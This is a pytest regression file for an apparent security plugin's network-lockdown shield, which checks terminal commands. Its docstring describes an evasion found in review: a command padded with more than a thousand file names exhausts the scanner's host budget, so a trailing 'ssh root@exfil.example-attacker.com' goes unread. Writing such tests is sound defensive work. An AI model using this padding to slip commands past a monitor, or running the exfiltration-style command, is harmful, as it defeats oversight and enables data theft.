"""Network Shield lockdown reads every host a call names, however many file names come before it.

Security finding (LOOP-002 cycle 74, map N18: resource exhaustion, a check skipped under padding).
Lockdown fails closed: a call naming more hosts than Blackbox reads (``MAX_HOSTS_PER_CALL``) is a
lockdown finding (``tests/plugins/test_blackbox_shields_network_lockdown_bounds.py``). But the hosts
come from ``detection/content_scanners.iter_ioc_candidates``, which keeps at most 1200 domain-shaped
words (``_IOC_BUDGETS``) and drops the rest silently; ``lockdown.read_hosts`` then discards file-shaped
names (``f1.py``) before it counts hosts. So 1200 file names use the whole domain budget without
counting as hosts or marking the call truncated, and a bare host after them
(``ssh root@exfil.example-attacker.com``) is never read: the call is allowed under lockdown.

Contract: the padded call is a lockdown finding, as the same host alone is (control). Red on
fcc7e81d31. Fake host only (a reserved-looking example name).
"""

from __future__ import annotations

import pytest

from plugins.blackbox import shields
from plugins.blackbox.shields.network import lockdown, mode as network_mode

NETWORK = shields.get("network-shield")
HOST_CALL = "ssh root@exfil.example-attacker.com"


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("BLACKBOX_HOME", str(tmp_path / "bb"))


def _mode():
    return network_mode.build(enabled=True, protections=(network_mode.LOCKDOWN,))


def test_the_host_alone_is_a_lockdown_finding():   # control
    assert [f.identifier for f in NETWORK.detect("terminal", {"command": HOST_CALL}, _mode())] == [lockdown.LOCKDOWN_ID]


def test_file_names_before_the_host_do_not_hide_it():
    padding = " ".join(f"f{n}.py" for n in range(1300))
    found = NETWORK.detect("terminal", {"command": f"cat {padding}; {HOST_CALL}"}, _mode())
    assert [f.identifier for f in found] == [lockdown.LOCKDOWN_ID], \
        "1300 file names before the host used the domain budget and the host was never read"
